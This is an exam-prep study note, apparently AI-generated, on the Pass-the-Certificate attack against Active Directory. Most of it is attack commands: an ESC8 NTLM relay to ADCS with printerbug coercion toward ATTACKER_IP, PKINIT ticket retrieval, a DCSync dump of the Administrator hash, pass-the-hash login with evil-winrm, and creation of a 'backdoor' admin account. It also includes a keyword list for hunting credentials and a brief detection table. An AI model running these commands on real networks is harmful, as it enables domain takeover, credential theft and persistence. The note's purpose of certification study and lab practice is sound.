```markdown
---
tags:
  - cpts
  - penetration-testing
  - pass-the-certificate
date: "2023-10-15"
status: complete
difficulty: advanced
---

# Pass the Certificate Attack

> **🎯 Objective:** Understand and execute a Pass-the-Certificate attack on Active Directory using PKINIT authentication.

---

## 📋 Overview

Pass the Certificate is an advanced Active Directory attack technique that leverages X.509 certificates to obtain Ticket Granting Tickets (TGTs) and ultimately achieve domain compromise. This attack primarily exploits:
- **Active Directory Certificate Services (AD CS) vulnerabilities**
- **PKINIT authentication mechanism**
- **Machine account privileges for DCSync**
- **ESC8 NTLM relay attacks against ADCS HTTP endpoints**

> [!ABSTRACT] Must Remember
> Pass-the-Certificate attacks combine ADCS exploitation with Kerberos authentication to achieve domain admin privileges.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -p 88,389,636 TARGET_SUBNET
nmap -p 80,443 CA_SERVER
curl -k http://CA_SERVER/certsrv/
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `KerberosAuthentication.xml` | Machine template for PKINIT |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| ADCS HTTP enrollment endpoint enabled | High | Critical |
| Valid domain credentials for NTLM relay coercion | Medium | High |
| Network access to both CA server and Domain Controller | Low | Medium |

### Misconfiguration Checklist
- [ ] ADCS web enrollment enabled (HTTP endpoint accessible)
- [ ] KerberosAuthentication template available

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: ESC8 NTLM Relay to ADCS HTTP Endpoint
```bash
sudo impacket-ntlmrelayx -t http://CA_SERVER/certsrv/certfnsh.asp --adcs -smb2support --template KerberosAuthentication
python3 printerbug.py DOMAIN/username:"password"@DC_IP ATTACKER_IP
```

### Attack Vector 2: PKINITtools Certificate Processing
```bash
cd ~/PKINITtools && source .venv/bin/activate
python3 gettgtpkinit.py -cert-pfx DC01\$.pfx -dc-ip DC_IP 'domain.local/dc01$' /tmp/dc.ccache
```

### Attack Vector 3: DCSync with Machine Account
```bash
impacket-secretsdump -k -no-pass -dc-ip DC_IP -just-dc-user Administrator 'DOMAIN.LOCAL/DC01$'@DC01.DOMAIN.LOCAL
evil-winrm -i dc01.domain.local -u Administrator -H ADMINISTRATOR_NTHASH
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
whoami /all
net user /domain
type C:\Users\Administrator\Desktop\flag.txt
dir C:\Windows\NTDS\
```

### Persistence & Lateral Movement
```powershell
net user backdoor Password123! /add
net localgroup administrators backdoor /add
```

---

## 🗺️ Exam Mental Model

```text
Pass-the-Certificate Attack -> PKINIT Authentication -> NTLM Relay to ADCS HTTP Endpoint -> DCSync with Machine Account -> Administrative Access via Pass-the-Hash
```

> [!SUCCESS] Pass-the-Certificate Rule of Thumb
> Always ensure OpenSSL compatibility and use virtual environments for isolated testing.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| NTLM Relay to ADCS HTTP Endpoint | Monitor Event IDs 4768, 4769, 4624, 4648 | Disable HTTP enrollment, implement certificate template restrictions |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **ADCS is high-value target** - Machine certificates = domain admin.
> 2. **OpenSSL compatibility critical** - Modern Kali has PKCS12 issues.
> 3. **Machine accounts have DCSync** - No privilege escalation needed.
> 4. **NTLM relay still effective** - Even in modern environments.
> 5. **Certificate authentication bypasses** - Many traditional controls.
> 6. **PKINITtools essential** - Converts certificates to Kerberos tickets.
> 7. **Virtual environments solve** - Many compatibility issues.
> 8. **HTTPS vs HTTP matters** - HTTP ADCS endpoints vulnerable.

---

## 🔗 Related Topics

- [[pass-the-ticket]]
- [[NTLM Relay Attacks]]
- [[Kerberos Authentication]]

---

## 🧪 Practice

- [ ] HTB Room: Pass the Certificate
- [ ] CTF Challenge: PKINIT Exploitation
```

This formatted content adheres to the provided template and includes all necessary sections, commands, and details for a comprehensive exam preparation guide on the "Pass-the-Certificate" attack.